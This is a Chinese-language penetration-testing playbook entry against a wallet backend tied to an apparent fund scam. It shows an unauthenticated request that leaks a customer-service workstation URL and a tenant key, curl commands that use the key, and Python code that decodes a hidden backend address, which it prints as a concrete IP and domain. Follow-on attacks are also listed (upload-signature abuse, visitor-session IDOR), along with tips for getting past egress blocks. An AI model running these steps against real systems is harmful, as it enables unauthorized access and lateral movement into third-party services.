# QTPay 钱包 /sys/public 未授权泄露 OCS 客服工作台入口与租户 key

## 0. 定位与性质
- 目标：资金盘配套「QTPay 钱包」后端（前端代号 antpay-h5），统一信封 `{"result":<int>,"msg":"...","data":{...}}`，前端 axios 固定注入 `terminal: 3`。
- 鉴权按路径白名单实现：`/sys/public` 在白名单内，`/member/*` 资金态接口真实校验 `access-token`（阴性对照见 KB `qtpay-antpay-h5-unauth-business-apis-login-handler-reachable`）。
- 本条不是「又一个可读 JSON」，而是从运营配置里**直接拿到另一个系统的入口凭据**：在线客服（OCS）工作台 URL + 租户级 key。

## 1. 匿名读取运营配置（核心请求）
```http
GET /sys/public HTTP/1.1
Host: <API_HOST>
terminal: 3
User-Agent: Mozilla/5.0
```
```json
200 {"result":200000,"msg":"成功","data":{"data":{
  "min_amount":"10",
  "static_url":"https://<CDN>/qt_master/",
  "manage":"https://<OCS_FRONT_1>/ac?key=<REDACTED>",
  "manage1":"https://<OCS_FRONT_2>:<PORT>/ac?key=<REDACTED>"
}},"timestamp":<ts>}
```
判据：`result == 200000` 且 `data.data.manage` / `manage1` 同时出现 `/ac?key=` 形式 URL。
- 两个字段通常指向同一套 OCS 构建的两个入口（一个域名 + CloudFront，一个裸 IP + nginx），key 相同，为 **32 位 hex 的租户级 access key**。
- 实测响应体约 325B；加上 `static_url`、`min_amount` 也是该接口的稳定字段。

## 2. 用 key 打开客服工作台前端
```bash
curl -sk --noproxy '*' -D - \
  'https://<OCS_FRONT>/ac?key=<KEY>' -o ac.html
```
判据：`HTTP 200`、`content-type: text/html`、约 21240B；正文为 OCS 的 deC 混淆壳 + `compileAssetsPath`（客服工作台 / 访客聊天 SPA）。

> 该前端有来源/出口风控：同一 key 复测时两个入口都出现过 `403 Forbidden`（146B nginx 页）。403 不代表 key 失效，只代表当前出口不被接受；**泄露结论以第 1 步为准**。

## 3. 从前端配置解出 OCS 真实后端
```bash
curl -sk --noproxy '*' 'https://<OCS_FRONT>/adapt.js'
```
```js
window._OCS=Object.assign((window._OCS||{}),{endpoint:"77 84 99 ... 61"})
```
`endpoint` 是**十进制字符码串**，不是明文。两步解：
```python
import re, base64
s = open('adapt.js').read()
codes = re.search(r'endpoint:"([0-9 ]+)"', s).group(1).split()
b64 = ''.join(chr(int(c)) for c in codes)   # 得到一段 base64
print(base64.b64decode(b64).decode())       # 177.5.180.142:3191,net.firstuseit.live
```
输出格式：`<OCS_BACKEND_IP>:<PORT>,<OCS_API_DOMAIN>`（逗号分隔，两个都是同一后端的可达地址）。

## 4. 拿到后端后的攻击面
OCS 为多租户客服中台，常见 API 命名空间（沿用同族实测条目）：
- `/api/v1/v/` 访客侧（`init` 用 cid=上面 key 换取访客 token）
- `/api/v1/u/`、`/api/v1/t/` 座席/租户侧
- `/api/v1/f/wj/tr` 文件上传

对应已沉淀打法：
- `ocs-在线客服中台-未授权签发对象存储上传签名-可写上传端点仅扩展名黑名单`
- `ocs-在线客服中台-访客会话越权读取-vid-idor`
- 负面：`ocs-客服中台-nginx-前缀-acl-绕过-api-v1-v-..-u-的-401-是应用-404-兜底`（别在前缀绕过上浪费时间）

## 5. 复现清单与常见失败原因
1. 每个请求都带 `terminal: 3`，否则路由不匹配（404 / 空 data）。
2. API 主机从 H5 bundle 的 `baseURL` 取，不要用页面域名。
3. host 必须直连（`--noproxy '*'`），否则代理页 200 造成假命中。
4. `/ac` 403 → 换出口，不要把风控当成 key 失效。
5. `adapt.js` 一定先做「字符码 → base64 → 明文」两次解码。
6. 只记录到「拿到入口/租户 key/后端地址」；没有换到客服会话之前，不要写成客服面已接管。

## 6. 边界
本次（首轮）未换取到客服会话，未读取任何聊天内容；复测时工作台前端已对本出口 403。影响面为：零凭据暴露客服系统入口主机、租户标识与后端地址，可作为横向攻击的起点资产。